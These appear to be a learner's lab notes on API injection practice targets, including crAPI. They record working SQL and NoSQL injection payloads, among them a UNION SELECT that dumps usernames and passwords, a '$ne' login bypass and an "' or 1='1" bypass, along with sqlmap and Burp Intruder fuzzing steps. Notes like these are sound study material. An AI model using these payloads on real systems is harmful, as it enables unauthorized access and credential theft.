Done on api-injection

- Try get coffee and explore
- capture request and send to intuder, select payload of fuzzing-sql injection and attack
- manually -->
- roast=5 or 1=1
- roast=5 UNION SELECT username,password,null,null from users
- sqlmap -r request.txt
- sqlmap -r request.txt --ignore-code

# NOSQL Injection

Done on api-nosql-injection

It gives list of current users
- capture login request
- the endpoint contains user and password
- do --> username=admin&password\[$ne]=random
- it worked

Can use regex to compare if password contains a word:
![[Pasted image 20250708201038.png]]


## SQL Login Bypass

Done on api-injection

input a' or 1='1 in password


Challenge:
In crapi shop add coupons is vulnerable to sql injection


Answer:
- capture request, send to intruder, clear placeholder and placeholder should the whole thing along with " "
- select sqlinjection payload, attack
- failed
- select /usr/share/seclists/fuzzing/databases/nosql
- turn of url encoding in payload encoding secion
- 
